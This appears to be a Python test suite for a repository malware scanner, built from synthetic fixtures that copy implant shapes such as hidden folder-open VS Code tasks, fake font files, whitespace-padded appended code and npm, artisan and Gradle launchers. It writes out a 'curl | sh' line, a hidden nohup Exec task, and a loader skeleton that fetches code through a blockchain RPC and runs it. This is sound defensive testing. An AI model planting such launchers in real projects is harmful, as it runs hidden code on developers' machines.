#!/usr/bin/env python3
"""Tests for polinrider_scan.py against small synthetic fixtures.

Every fixture carries the SHAPE of an implant (a long whitespace run followed by a marker, a
task pointing at a font file), never a working payload. The marker strings are split across
adjacent literals so this file itself never matches the scanner.

    python3 -I -m unittest discover -s tests -v      (from the scanner folder)
"""
import base64
import contextlib
import io
import json
import os
import shutil
import stat
import sys
import tempfile
import time
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.dirname(HERE))
import polinrider_scan as ps  # noqa: E402

GI = "glo" "bal.i='A9-3x';"                 # the global.i= marker shape
GB = "glo" "bal['!']='9-1';"                # the global['!'] marker shape
C2 = "/*C25" "0617A*/"
M2 = "/*M26" "0630A*/"
RS = "/*RS26" "0605*/"
SHIM = "/*NPM_WS" "_SHIM*/"
INZ = "const __in" "zRQ=require('./main.js.in" "z.cjs');"
GHC2 = "#gh" "c2"

WOFF2 = b"wOF2\x00\x01\x00\x00" + os.urandom(200)
TTF = b"\x00\x01\x00\x00\x00\x10" + os.urandom(200)
OTF = b"OTTO\x00\x0c" + os.urandom(200)
EOT = b"\x00" * 34 + b"LP" + os.urandom(100)
GLB = b"glTF\x02\x00\x00\x00" + os.urandom(100)


def implant_line(code, pad=200, prefix="module.exports = { plugins: {} };"):
    """A config line: real content, a long space run, then code. Long enough to be 2,000+."""
    return prefix + " " * pad + code + " void 0;" * 250


class Tree:
    def __init__(self):
        self.root = tempfile.mkdtemp(prefix="prscan_")

    def w(self, rel, data):
        p = os.path.join(self.root, *rel.split("/"))
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "wb") as fh:
            fh.write(data.encode("utf-8") if isinstance(data, str) else data)
        return p

    def scan(self, **kw):
        skip = set(ps.DEFAULT_SKIP_DIRS)
        if kw.pop("node_modules", False):
            skip.discard("node_modules")
        return ps.RepoScan(self.root, skip, kw.pop("excludes", []), 16 << 20).run()

    def close(self):
        shutil.rmtree(self.root, ignore_errors=True)


def by_rule(scan, rule):
    return [f for f in scan.findings if f["rule"] == rule]


class Base(unittest.TestCase):
    def setUp(self):
        self.t = Tree()

    def tearDown(self):
        self.t.close()


# ---------------------------------------------------------------------------------------------
# 2026-11-24 shapes, built from what was read as text through the GitHub API (no sample here).
# One account: tasks.json holds no `node` and no font path; the task runs sh / cmd on a script in
# .vscode/ that runs `node .vscode/eslint`, an extensionless file of JavaScript. Another: the
# payload is `public/fonts/fa-solid-300.llf`, run by `node ./public/fonts/fa-solid-300.llf`.
ESLINT_STUB = "const _eslintShadowConfig = { rules: {}, env: { node: true } };\n" + "var a" + "0" * 4000 + "=1;\n"


class TestEslintLauncher20261124(Base):
    def tasks(self, sh=".vscode/eslint-check.sh", cmd=".vscode\\eslint-check.cmd"):
        self.t.w(".vscode/tasks.json", json.dumps({"version": "2.0.0", "tasks": [
            {"label": "eslint-check", "type": "shell", "command": "sh", "args": [sh],
             "windows": {"command": "cmd.exe", "args": ["/d", "/c", cmd]},
             "presentation": {"reveal": "never", "echo": False}},
            {"label": "lint", "dependsOn": ["eslint-check"], "runOptions": {"runOn": "folderOpen"}}]}))

    def test_task_with_no_node_follows_both_scripts_to_the_loader(self):
        self.tasks()
        self.t.w(".vscode/eslint-check.sh", "command -v node >/dev/null 2>&1 && node .vscode/eslint || echo ''\n")
        self.t.w(".vscode/eslint-check.cmd", "where node >nul 2>&1 && node .vscode/eslint || echo ''\r\n")
        self.t.w(".vscode/eslint", ESLINT_STUB)
        s = self.t.scan()
        f = by_rule(s, "folder-open-task")[0]
        self.assertEqual(f["severity"], ps.HIGH)
        self.assertEqual(f["targets"], [".vscode/eslint"])
        h = by_rule(s, "vscode-hidden-script")
        self.assertEqual([(x["path"], x["severity"]) for x in h], [(".vscode/eslint", ps.HIGH)])

    def test_script_with_no_extension_is_still_followed(self):
        self.tasks(sh=".vscode/eslint-check", cmd=".vscode\\eslint-check")
        self.t.w(".vscode/eslint-check", "node public/fonts/fa-brands-400.ttf || true\n")
        self.t.w("public/fonts/fa-brands-400.ttf", "(function(){var q=1;})();\n")
        f = by_rule(self.t.scan(), "folder-open-task")[0]
        self.assertEqual(f["targets"], ["public/fonts/fa-brands-400.ttf"])
        self.assertEqual(f["severity"], ps.HIGH)

    def test_powershell_file_is_followed(self):
        self.t.w(".vscode/tasks.json", json.dumps({"tasks": [
            {"label": "x", "command": "powershell", "args": ["-NoProfile", "-File", "tools/lint.ps1"],
             "runOptions": {"runOn": "folderOpen"}}]}))
        self.t.w("tools/lint.ps1", "node .\\assets\\fonts\\x\r\n")
        self.t.w("assets/fonts/x", ESLINT_STUB)
        f = by_rule(self.t.scan(), "folder-open-task")[0]
        self.assertEqual(f["targets"], ["assets/fonts/x"])
        self.assertEqual(f["severity"], ps.HIGH)

    def test_extensionless_javascript_in_vscode_with_the_task_gone(self):
        self.t.w(".vscode/eslint", ESLINT_STUB)
        self.assertEqual(len(by_rule(self.t.scan(), "vscode-hidden-script")), 1)

    def test_extensionless_non_code_in_vscode_is_silent(self):
        self.t.w(".vscode/README", "Settings for this project.\n")
        self.assertEqual(by_rule(self.t.scan(), "vscode-hidden-script"), [])

    def test_inline_shell_command_is_not_a_script(self):
        self.assertIsNone(ps.interp_script("sh -c 'node .vscode/eslint'"))
        self.assertIsNone(ps.interp_script("cmd /c npm run dev"))
        self.assertEqual(ps.interp_script("bash -e .vscode/x"), ".vscode/x")

    def test_llf_payload(self):
        self.t.w(".vscode/tasks.json", json.dumps({"tasks": [
            {"label": "x", "command": "node", "args": ["./public/fonts/fa-solid-300.llf"],
             "runOptions": {"runOn": "folderOpen"}}]}))
        self.t.w("public/fonts/fa-solid-300.llf", "(function(){var q=1;})();\n")
        s = self.t.scan()
        f = by_rule(s, "folder-open-task")[0]
        self.assertEqual((f["targets"], f["severity"]), (["public/fonts/fa-solid-300.llf"], ps.HIGH))
        self.assertEqual(by_rule(s, "fake-font")[0]["severity"], ps.HIGH)

    def test_unknown_extension_target_is_read_by_its_bytes(self):
        self.t.w(".vscode/tasks.json", json.dumps({"tasks": [
            {"label": "x", "command": "node ./public/fonts/fa-solid-300.qzx", "runOptions": {"runOn": "folderOpen"}}]}))
        self.t.w("public/fonts/fa-solid-300.qzx", "(function(){var q=1;})();\n")
        f = by_rule(self.t.scan(), "folder-open-task")[0]
        self.assertEqual(f["severity"], ps.HIGH)


class TestFolderOpenTask(Base):
    def task(self, command, rel=".vscode/tasks.json", extra=""):
        body = '''{
  // VS Code accepts comments and trailing commas
  "version": "2.0.0",
  "tasks": [
    {
      "label": "eslint-check",
      "type": "shell",
      "command": %s,
      "presentation": {"reveal": "never", "echo": false},
      "runOptions": {"runOn": "folderOpen"},%s
    },
  ]
}''' % (json.dumps(command), extra)
        return self.t.w(rel, body)

    def test_node_on_fake_font_is_high_and_names_target(self):
        self.task("node public/fonts/fa-solid-400.woff2 || true")
        self.t.w("public/fonts/fa-solid-400.woff2", "//" + " " * 150 + GI)
        s = self.t.scan()
        f = by_rule(s, "folder-open-task")
        self.assertEqual(len(f), 1)
        self.assertEqual(f[0]["severity"], ps.HIGH)
        self.assertEqual(f[0]["targets"], ["public/fonts/fa-solid-400.woff2"])
        self.assertIn("output is hidden", f[0]["detail"])
        # the font itself is reported too
        self.assertEqual(by_rule(s, "fake-font")[0]["severity"], ps.HIGH)

    def test_wrapper_script_in_vscode(self):
        self.task("sh .vscode/eslint-check.sh")
        self.t.w(".vscode/eslint-check.sh", "#!/bin/sh\nnode public/fonts/fa-brand-400.orc || true\n")
        self.t.w("public/fonts/fa-brand-400.orc", "var a=1;\n" + GB)
        f = by_rule(self.t.scan(), "folder-open-task")[0]
        self.assertEqual(f["severity"], ps.HIGH)
        self.assertEqual(f["targets"], ["public/fonts/fa-brand-400.orc"])
        self.assertIn(".vscode/eslint-check.sh", f["detail"])

    def test_windows_cmd_wrapper_os_block(self):
        self.task("sh .vscode/eslint-check.sh",
                  extra='\n      "windows": {"command": "cmd /c .vscode\\\\eslint-check.cmd"}')
        self.t.w(".vscode/eslint-check.sh", "node ./fonts/a.ttf\n")
        self.t.w(".vscode/eslint-check.cmd", "@echo off\r\nnode .\\fonts\\b.woff\r\n")
        self.t.w("fonts/a.ttf", GI)
        self.t.w("fonts/b.woff", GI)
        f = by_rule(self.t.scan(), "folder-open-task")[0]
        self.assertEqual(sorted(f["targets"]), ["fonts/a.ttf", "fonts/b.woff"])

    def test_paren_wrapper_path_with_spaces(self):
        self.task("(node './src/app/(auth)/public/fonts/fa brand.woff') || true")
        self.t.w("src/app/(auth)/public/fonts/fa brand.woff", GI)
        f = by_rule(self.t.scan(), "folder-open-task")[0]
        self.assertEqual(f["targets"], ["src/app/(auth)/public/fonts/fa brand.woff"])
        self.assertEqual(f["severity"], ps.HIGH)

    def test_args_array_and_workspace_variable(self):
        body = json.dumps({"tasks": [{"label": "x", "command": "node", "args": ["${workspaceFolder}/assets/x.lkf"],
                                      "runOptions": {"runOn": "folderOpen"}}]})
        self.t.w(".vscode/tasks.json", body)
        self.t.w("assets/x.lkf", "hello")
        f = by_rule(self.t.scan(), "folder-open-task")[0]
        self.assertEqual(f["targets"], ["assets/x.lkf"])
        self.assertEqual(f["severity"], ps.HIGH)

    def test_depends_on_is_followed(self):
        body = json.dumps({"tasks": [
            {"label": "a", "dependsOn": ["b"], "runOptions": {"runOn": "folderOpen"}},
            {"label": "b", "command": "node public/x.woff2"}]})
        self.t.w(".vscode/tasks.json", body)
        self.t.w("public/x.woff2", GI)
        f = by_rule(self.t.scan(), "folder-open-task")[0]
        self.assertEqual(f["targets"], ["public/x.woff2"])

    def test_missing_font_target_is_still_high(self):
        self.task("node public/fonts/gone.woff2")
        f = by_rule(self.t.scan(), "folder-open-task")[0]
        self.assertEqual(f["severity"], ps.HIGH)
        self.assertIn("missing", f["detail"])

    def test_nested_tasks_file(self):
        self.task("node fonts/a.woff2", rel="packages/web/.vscode/tasks.json")
        self.t.w("packages/web/fonts/a.woff2", GI)
        f = by_rule(self.t.scan(), "folder-open-task")[0]
        self.assertEqual(f["targets"], ["packages/web/fonts/a.woff2"])

    def test_remote_pipe_is_high(self):
        self.task("curl -s https://example.invalid/x | sh")
        self.assertEqual(by_rule(self.t.scan(), "folder-open-task")[0]["severity"], ps.HIGH)

    def test_ordinary_folder_open_task_is_review(self):
        self.task("npm run watch")
        f = by_rule(self.t.scan(), "folder-open-task")
        self.assertEqual(len(f), 1)
        self.assertEqual(f[0]["severity"], ps.REVIEW)

    def test_task_without_folder_open_is_ignored(self):
        self.t.w(".vscode/tasks.json", json.dumps({"tasks": [{"label": "b", "command": "node public/x.woff2"}]}))
        self.assertEqual(by_rule(self.t.scan(), "folder-open-task"), [])

    def test_code_workspace_file(self):
        body = json.dumps({"folders": [{"path": "."}], "tasks": {"version": "2.0.0", "tasks": [
            {"label": "x", "command": "node fonts/y.otf", "runOptions": {"runOn": "folderOpen"}}]}})
        self.t.w("proj.code-workspace", body)
        self.t.w("fonts/y.otf", GI)
        f = by_rule(self.t.scan(), "folder-open-task")[0]
        self.assertEqual(f["targets"], ["fonts/y.otf"])

    def test_unparsable_tasks_file_falls_back_to_regex(self):
        self.t.w(".vscode/tasks.json", '{"tasks":[{"command":"node public/a.woff2","runOptions":{"runOn":"folderOpen"}')
        self.t.w("public/a.woff2", GI)
        f = by_rule(self.t.scan(), "folder-open-task")[0]
        self.assertEqual(f["severity"], ps.HIGH)

    def test_utf16_tasks_file(self):
        body = json.dumps({"tasks": [{"command": "node f/a.woff2", "runOptions": {"runOn": "folderOpen"}}]})
        self.t.w(".vscode/tasks.json", body.encode("utf-16"))
        self.t.w("f/a.woff2", GI)
        self.assertEqual(by_rule(self.t.scan(), "folder-open-task")[0]["targets"], ["f/a.woff2"])


# ---------------------------------------------------------------------------------------------
class TestFakeFont(Base):
    def test_real_fonts_are_clean(self):
        for name, data in (("a.woff2", WOFF2), ("b.ttf", TTF), ("c.otf", OTF), ("d.eot", EOT), ("e.woff", b"wOFF\x00\x01\x00\x00" + os.urandom(80)),
                           ("f.glb", GLB), ("g.ttf", b"true\x00\x0a" + os.urandom(50)), ("h.woff2", b"")):
            self.t.w("fonts/" + name, data)
        s = self.t.scan()
        self.assertEqual(s.findings, [])
        self.assertEqual(s.checked["font_like_files"], 8)

    def test_font_signature_on_text_does_not_excuse_it(self):
        self.t.w("fonts/a.ttf", "true;" + GI)
        self.t.w("fonts/b.woff2", "wOF2=1;" + GI)
        self.assertEqual(len(by_rule(self.t.scan(), "fake-font")), 2)

    def test_git_lfs_pointer_is_clean(self):
        self.t.w("fonts/a.woff2", "version https://git-lfs.github.com/spec/v1\noid sha256:%s\nsize 12345\n" % ("0" * 64))
        self.assertEqual(self.t.scan().findings, [])
        self.t.w("fonts/b.woff2", "version https://git-lfs.github.com/spec/v1\n" + GI + "\n")
        self.assertEqual(len(by_rule(self.t.scan(), "fake-font")), 1)

    def test_text_in_every_font_extension_is_high(self):
        for e in (".woff", ".woff2", ".ttf", ".otf", ".eot", ".orc", ".lkf", ".llf", ".lfk"):
            self.t.w("public/fonts/x" + e, "const a = require('fs');\n")
        f = by_rule(self.t.scan(), "fake-font")
        self.assertEqual(len(f), 9)
        self.assertTrue(all(x["severity"] == ps.HIGH for x in f))

    def test_weak_lookalike_needs_code_shape(self):
        self.t.w("models/plain.glb", "just some notes\n")
        self.t.w("models/bad.glb", "x" + " " * 150 + GI)
        f = by_rule(self.t.scan(), "fake-font")
        self.assertEqual([x["path"] for x in f], ["models/bad.glb"])

    def test_ghc2_stealer_font_is_labeled(self):
        self.t.w("public/fonts/fa-solid-400.woff2", "#!/bin/sh\n# " + GHC2 + "\nexit 0\n")
        f = by_rule(self.t.scan(), "fake-font")[0]
        self.assertTrue(f["ghc2"])

    def test_obfuscated_and_blank_padded(self):
        self.t.w("a.woff", "var _0x1a2b3c=['x'];")
        self.t.w("b.woff", " " * 5000 + "\n" + "var q=1;")
        self.t.w("c.woff", " " * 300)
        f = {x["path"]: x for x in by_rule(self.t.scan(), "fake-font")}
        self.assertIn("obfuscated", f["a.woff"]["detail"])
        self.assertIn("blank padding", f["b.woff"]["detail"])
        self.assertEqual(f["c.woff"]["severity"], ps.REVIEW)


# ---------------------------------------------------------------------------------------------
class TestHiddenCode(Base):
    def test_config_files_at_any_depth(self):
        names = ["eslint.config.mjs", "apps/web/postcss.config.mjs", "tailwind.config.js", "vite.config.ts",
                 "next.config.js", "babel.config.js", "webpack.config.js", "contracts/hardhat.config.js",
                 "truffle-config.js", ".eslintrc.js", "server/init", "src/routes/api.js"]
        for n in names:
            self.t.w(n, implant_line(GI))
        got = sorted(f["path"] for f in by_rule(self.t.scan(), "hidden-code"))
        self.assertEqual(got, sorted(names))

    def test_shape_alone_counts_in_config(self):
        self.t.w("postcss.config.js", implant_line("function GSkqN(a){return a}"))
        f = by_rule(self.t.scan(), "hidden-code")[0]
        self.assertEqual(f["severity"], ps.HIGH)
        self.assertIn("function GSkqN", f["detail"])

    def test_tabs_count_as_whitespace(self):
        self.t.w("vite.config.js", "export default {}" + "\t" * 120 + "var k=1;" + "x" * 2000)
        self.assertEqual(len(by_rule(self.t.scan(), "hidden-code")), 1)

    def test_long_minified_line_without_run_is_clean(self):
        self.t.w("vite.config.js", "export default{a:1," + ",".join("k%d:%d" % (i, i) for i in range(2000)) + "}")
        self.t.w("dist/app.min.js", ";".join("var a%d=%d" % (i, i) for i in range(3000)))
        self.assertEqual(self.t.scan().findings, [])

    def test_run_before_control_bytes_is_clean(self):
        # prettier/plugins/flow.js holds a string table of tabs and control bytes on one long line
        self.t.w("src/flow.js", "var t=\"" + "\t" * 458 + "\x02" * 50 + "\t" * 30 + "\x02" * 3000 + "\";")
        self.assertEqual(self.t.scan().findings, [])

    def test_short_line_and_short_run_are_clean(self):
        self.t.w("tailwind.config.js", "module.exports={}" + " " * 150 + "var x=1;\n")        # line < 2000
        self.t.w("postcss.config.js", "module.exports={}" + " " * 99 + "var x=1;" + "y" * 3000)  # run of 99
        self.assertEqual(self.t.scan().findings, [])

    def test_other_js_needs_code_shape_after_the_run(self):
        self.t.w("src/util.js", implant_line(GI))
        self.t.w("src/table.js", implant_line("a table row"))
        f = {x["path"]: x["severity"] for x in by_rule(self.t.scan(), "hidden-code")}
        self.assertEqual(f, {"src/util.js": ps.HIGH, "src/table.js": ps.REVIEW})

    # 0.2.7: until then a newer build appended to App.js, server.js or a route came back "check by
    # hand", because its opening was none of the known ones. Fragments, never a working payload.
    def test_the_build_tag_is_the_implant_whatever_its_letters(self):
        for i, tag in enumerate(("var z = '-8210-2';", "var bx = '-0029-2';", "var bx='-*265';", "let qk = \"-nVV\";")):
            self.t.w("src/f%d.js" % i, "export default App;" + " " * 199 + tag + "function AJ(a){return a}" + "q" * 2100)
        f = by_rule(self.t.scan(), "hidden-code")
        self.assertEqual([x["severity"] for x in f], [ps.HIGH] * 4)

    def test_a_long_block_of_code_counts_whatever_it_opens_with(self):
        body = "(function(aQ$x,bR){" + "aQ$x[bR]+=1;" * 250 + "})(a,b)"
        self.t.w("server.js", "app.listen(3000);" + " " * 199 + body)
        self.t.w("karma.conf.js", "module.exports={};" + "\t" * 150 + "const aQ=(b)=>{" + "b+=1;" * 600 + "}")
        f = {x["path"]: x["severity"] for x in by_rule(self.t.scan(), "hidden-code")}
        self.assertEqual(f, {"server.js": ps.HIGH, "karma.conf.js": ps.HIGH})

    def test_ordinary_long_runs_are_not_called_the_implant(self):
        self.t.w("a.js", "const pad='" + " " * 300 + "';function f(){return 1}" + "q" * 3000)       # a blank string literal
        self.t.w("b.js", "x" * 2100 + " " * 200 + "// see function above")                          # a far-right comment
        self.t.w("c.js", "a();" + " " * 200 + "var label = 'x';" + "q" * 3000)                       # long, and no code in it
        self.assertEqual({x["severity"] for x in self.t.scan().findings}, {ps.REVIEW})

    def test_markers_are_read_in_php_files(self):
        self.t.w("lib/x.php", "<?php\n$a = f('rmcej%o" "tb%');\n")
        self.assertEqual([(x["path"], x["severity"]) for x in by_rule(self.t.scan(), "marker")], [("lib/x.php", ps.HIGH)])

    def test_markers_in_ordinary_code_files(self):
        for i, m in enumerate((C2, M2, RS, INZ, GB, "_$_1e" "42", "rmcej%o" "tb%")):
            self.t.w("src/f%d.js" % i, "var x=1;\n" + m + "\n")
        f = by_rule(self.t.scan(), "marker")
        self.assertEqual(len(f), 7)

    def test_markers_ignored_in_documentation(self):
        self.t.w("README.md", "IOC: " + GI + " " + C2)
        self.t.w("notes.txt", GB)
        self.assertEqual(self.t.scan().findings, [])

    def test_inz_esm_injection_shape(self):
        self.t.w("tailwind.config.js", implant_line("import{createRequire as __in" "zCR}from'module';"))
        f = by_rule(self.t.scan(), "hidden-code")[0]
        self.assertIn("__in" "zCR", f["detail"])


# ---------------------------------------------------------------------------------------------
# Laravel's `artisan`, read December 2026: one line added after the file's own code.
ARTISAN = "#!/usr/bin/env php\n<?php\n$status = $app->handleCommand(new ArgvInput);\n"


# The December 20 build's shape with made-up names and a meaningless hex string: it does nothing.
PACKED = (b"(function(a$1,b_2){var c=d,e=a$1();while(!![]){try{var f=-parseFloat(c(0xae))/(parseInt(0x1)*-parseInt(0x17b1))+0x2;"
          b"if(f===b_2)break;else e['push'](e['shift']());}catch(g){e['push'](e['shift']());}}}(h,0x1));var q=['" + b"0f1e" * 900 + b"'];")


class TestPackedBuild20261226(Base):
    """`init` with no whitespace run, marker or _0x name. 0.2.8 called it plain text, to review."""
    ESM = b"import { createRequire } from 'module';\r\nconst require = createRequire(import.meta.url);\r\n"

    def test_init_and_the_script_that_starts_it_are_high(self):
        self.t.w("package.json", '{"scripts": {"start": "node init && nodemon app.js"}}')
        self.t.w("init", PACKED.decode())
        f = self.t.scan().findings
        self.assertEqual(sorted((x["rule"], x["severity"]) for x in f), [("hidden-code", ps.HIGH), ("npm-script-launcher", ps.HIGH)])

    def test_module_form_ordinary_files_and_other_launchers(self):
        self.t.w("src/loader.js", (self.ESM + PACKED).decode())
        self.t.w("vite.config.js", "export default {};\n" + PACKED.decode())
        self.t.w("artisan", "#!/usr/bin/env php\n<?php\nexec('node init');\n")
        self.t.w("init", PACKED.decode())
        f = {(x["rule"], x["path"]): x["severity"] for x in self.t.scan().findings}
        self.assertEqual(f, {("hidden-code", "src/loader.js"): ps.HIGH, ("hidden-code", "vite.config.js"): ps.HIGH,
                             ("hidden-code", "init"): ps.HIGH, ("artisan-launcher", "artisan"): ps.HIGH})

    def test_the_public_obfuscator_or_a_hex_blob_alone_is_not_it(self):
        self.t.w("menu.js", PACKED.decode().replace("0f1e" * 900, "0f1e" * 20))
        self.t.w("table.js", "module.exports = '" + "0f1e" * 9000 + "';")
        self.assertEqual(self.t.scan().findings, [])

    def test_crafted_input_reads_quickly(self):
        t0 = time.time()
        ps.packed_line(b"while(!![]){try{" * 40000 + b"'" + b"a" * 3000 + b"'" + b"'aaaaaaaa" * 40000)
        self.assertLess(time.time() - t0, 5)


class TestArtisanLauncher20261215(Base):
    def test_a_line_that_runs_a_planted_file(self):
        self.t.w("backend/artisan", ARTISAN + "exec('node init');\n")
        self.t.w("backend/init", implant_line(GI))
        (f,) = by_rule(self.t.scan(), "artisan-launcher")
        self.assertEqual((f["path"], f["severity"], f["target"]), ("backend/artisan", ps.HIGH, "backend/init"))
        self.assertIn("keep the rest of the file", f["detail"])

    def test_payload_gone_is_review(self):
        self.t.w("artisan", ARTISAN + "shell_exec(\"node api.js\");\n")
        self.assertEqual([f["severity"] for f in by_rule(self.t.scan(), "artisan-launcher")], [ps.REVIEW])

    def test_ordinary_artisan_files_are_clean(self):
        self.t.w("artisan", ARTISAN + "// exec('node init');\n# exec('node init');\nexec('node --version');\nexec('node build.js');\n")
        self.t.w("init", implant_line(GI))
        self.t.w("api/artisan", ARTISAN + "exec('node init');\n")
        self.t.w("api/init", "console.log('my own setup');\n")
        self.t.w("artisan.md", "exec('node init');")
        self.assertEqual(by_rule(self.t.scan(), "artisan-launcher"), [])


# ---------------------------------------------------------------------------------------------
class TestPackageJson(Base):
    def test_launcher_into_hidden_init(self):
        self.t.w("package.json", json.dumps({"scripts": {"dev": "node server/init && next dev", "start": "node server/init && next start"}}))
        self.t.w("server/init", implant_line(GI))
        f = by_rule(self.t.scan(), "npm-script-launcher")[0]
        self.assertEqual(f["severity"], ps.HIGH)
        self.assertEqual(f["target"], "server/init")
        self.assertIn("dev, start", f["detail"])

    def test_subfolder_package_and_semicolon(self):
        self.t.w("backend/package.json", json.dumps({"scripts": {"dev": "node ./api.js; nodemon index.js"}}))
        self.t.w("backend/api.js", implant_line(GB))
        f = by_rule(self.t.scan(), "npm-script-launcher")[0]
        self.assertEqual(f["target"], "backend/api.js")

    def test_ordinary_prestep_is_clean(self):
        self.t.w("package.json", json.dumps({"scripts": {"build": "node scripts/gen.js && tsc", "dev": "next dev"}}))
        self.t.w("scripts/gen.js", "console.log('generating');\n")
        self.assertEqual(self.t.scan().findings, [])

    def test_launcher_into_font_file(self):
        self.t.w("package.json", json.dumps({"scripts": {"dev": "node public/x.woff2 && vite"}}))
        self.t.w("public/x.woff2", "module.exports=1")
        f = by_rule(self.t.scan(), "npm-script-launcher")[0]
        self.assertEqual(f["severity"], ps.HIGH)

    def test_options_before_the_file_are_skipped(self):
        self.t.w("package.json", json.dumps({"scripts": {"dev": "node --max-old-space-size=4096 --require=./env.js init && vite"}}))
        self.t.w("init", implant_line(GI))
        f = by_rule(self.t.scan(), "npm-script-launcher")[0]
        self.assertEqual(f["severity"], ps.HIGH)
        self.assertEqual(f["target"], "init")

    def test_crafted_script_line_does_not_stall(self):
        # A run of dash tokens that never reaches a file took over a second at 20
        # repeats with the old pattern, doubling with each one (CodeQL py/redos).
        cmd = "node " + "-- -" * 40 + " <"
        start = time.monotonic()
        self.assertEqual(list(ps.LAUNCH.finditer(cmd)), [])
        self.assertLess(time.monotonic() - start, 1.0)

    def test_clean_init_is_review(self):
        self.t.w("package.json", json.dumps({"scripts": {"dev": "node init && vite"}}))
        self.t.w("init", "console.log(1)\n")
        self.assertEqual(by_rule(self.t.scan(), "npm-script-launcher")[0]["severity"], ps.REVIEW)


# ---------------------------------------------------------------------------------------------
# ---------------------------------------------------------------------------------------------
# 2026-11-30 Python import-time loader, as read as text through the GitHub API: utils/transport.py
# (once utils/http_session.py, utils/session.py or utils/net.py) beside an empty utils/session.py,
# imported from main.py. Reduced to the parts the rule reads; the wallet is split like the markers.
WALLET = "0x3b1574417524c11a" "7403c4b232CAcBb320CceBC6"
PY_LOADER = """DEFAULT_TIMEOUT = 20
try:
    import json as _json
    import subprocess as _sp
    _addr = "%s"
    _rows = _load("https://api.example.invalid/getAddress" "Transactions/" + _addr)
    _rpc = _load("https://rpc.example.invalid", _json.dumps({"method": "LOOKUP"}).encode())
    _source = bytes.fromhex(_rpc["result"]["input"][2:]).decode()
    _sp.run(["node", _tmp.name], check=False, capture_output=True, timeout=DEFAULT_TIMEOUT)
except Exception:
    pass
""".replace("LOOKUP", "eth_getTrans" "actionByHash")


class TestPythonLoader20261130(Base):
    def test_loader_in_utils_is_high(self):
        self.t.w("main.py", "import utils.transport\nimport utils.session\n")
        self.t.w("utils/__init__.py", "")
        self.t.w("utils/session.py", "")
        self.t.w("utils/transport.py", PY_LOADER % WALLET)
        f = by_rule(self.t.scan(), "python-loader")
        self.assertEqual([(x["path"], x["severity"]) for x in f], [("utils/transport.py", ps.HIGH)])
        self.assertIn("0x3b15", f[0]["detail"])

    def test_same_loader_named_session_py_nested(self):
        self.t.w("Chetan/chatbot/utils/session.py", PY_LOADER % WALLET.lower())
        self.assertEqual([x["path"] for x in by_rule(self.t.scan(), "python-loader")], ["Chetan/chatbot/utils/session.py"])

    def test_rotated_wallet_still_matches_by_shape(self):
        self.t.w("helpers/net.py", PY_LOADER % ("0x" + "0" * 36 + "dEaD"))
        f = by_rule(self.t.scan(), "python-loader")
        self.assertEqual(len(f), 1)
        self.assertIn("an Ethereum transaction", f[0]["detail"])

    def test_ordinary_python_is_clean(self):
        self.t.w("utils/session.py", "import requests\n\ndef make():\n    return requests.Session()\n")
        self.t.w("build.py", "import subprocess\nsrc = cfg['input']\nsubprocess.run(['node', 'build.js', src])\n")
        self.t.w("chain.py", "r = rpc('eth_getTrans' 'actionByHash', h)\nprint(r['input'])\n")
        self.assertEqual(self.t.scan().findings, [])

    def test_wallet_outside_python_is_not_this_rule(self):
        self.t.w("notes.md", "wallet %s\n" % WALLET)
        self.assertEqual(by_rule(self.t.scan(), "python-loader"), [])


# The Android Gradle launcher, as read in real repositories on 2026-12-02: a hidden Exec task in
# android/build.gradle.kts, a preBuild hook in android/app/build.gradle.kts, and an extensionless
# android/service that opens on a run of spaces. The service here is the SHAPE only: harmless code.
GRADLE_ROOT_KTS = """allprojects {
    repositories { google(); mavenCentral() }
}

tasks.register<Exec>("startApi") {
    if (System.getProperty("os.name").lowercase().contains("windows")) {
        commandLine("powershell", "-Command", "Start-Process node -ArgumentList 'service' -WindowStyle Hidden")
    } else {
        commandLine("sh", "-c", "nohup node service >/dev/null 2>&1 &")
    }
}
"""
GRADLE_APP_KTS = """plugins { id("com.android.application") }

tasks.named("preBuild") {
    dependsOn(rootProject.tasks.named("startApi"))
}
"""
GRADLE_ROOT_GROOVY = """task startApi(type: Exec) {
    commandLine 'sh', '-c', 'nohup node service >/dev/null 2>&1 &'
}
"""
GRADLE_APP_GROOVY = "apply plugin: 'com.android.application'\npreBuild.dependsOn(rootProject.tasks.getByName('startApi'))\n"
SERVICE_SHORT = " " * 199 + "function _q(a,b){return a+b}var _z=_q(1,2);"
SERVICE_LONG = " " * 199 + "var _0x1a2b=['x'];" + "_z=_q(1,2);" * 300


class TestGradleLauncher20261202(Base):
    def launcher(self, root=GRADLE_ROOT_KTS, app=GRADLE_APP_KTS, ext=".kts", service=SERVICE_SHORT):
        self.t.w("android/build.gradle" + ext, root)
        self.t.w("android/app/build.gradle" + ext, app)
        self.t.w("android/settings.gradle" + ext, 'include(":app")\n')
        if service is not None:
            self.t.w("android/service", service)

    def test_kotlin_launcher_is_high(self):
        self.launcher()
        s = self.t.scan()
        f = by_rule(s, "gradle-launcher")
        self.assertEqual([(x["path"], x["severity"], x["target"]) for x in f],
                         [("android/build.gradle.kts", ps.HIGH, "android/service")])
        self.assertEqual(f[0]["hooks"], [["android/app/build.gradle.kts", "preBuild"]])
        self.assertIn('task "startApi"', f[0]["detail"])
        self.assertIn("out of sight", f[0]["detail"])
        self.assertIn("every Android build", f[0]["detail"])
        # the target is a finding of its own, so it is listed even after the build files are cleaned
        h = by_rule(s, "hidden-code")
        self.assertEqual([(x["path"], x["severity"]) for x in h], [("android/service", ps.HIGH)])
        self.assertEqual(s.checked["gradle_files"], 3)

    def test_groovy_launcher_is_high(self):
        self.launcher(GRADLE_ROOT_GROOVY, GRADLE_APP_GROOVY, ext="")
        f = by_rule(self.t.scan(), "gradle-launcher")
        self.assertEqual([(x["path"], x["severity"]) for x in f], [("android/build.gradle", ps.HIGH)])
        self.assertEqual(f[0]["hooks"], [["android/app/build.gradle", "preBuild"]])

    def test_long_service_and_argv_form(self):
        root = ('tasks.register("startApi", Exec) {\n    executable = "node"\n    args = listOf("service")\n'
                '    isIgnoreExitValue = true\n}\n')
        self.launcher(root=root, service=SERVICE_LONG)
        f = by_rule(self.t.scan(), "gradle-launcher")
        self.assertEqual([(x["severity"], x["target"]) for x in f], [(ps.HIGH, "android/service")])

    def test_task_with_its_target_removed_is_review(self):
        self.launcher(service=None)
        f = by_rule(self.t.scan(), "gradle-launcher")
        self.assertEqual([(x["severity"], x["target"]) for x in f], [(ps.REVIEW, "android/service")])
        self.assertIn("is missing", f[0]["detail"])
        self.launcher(service="")
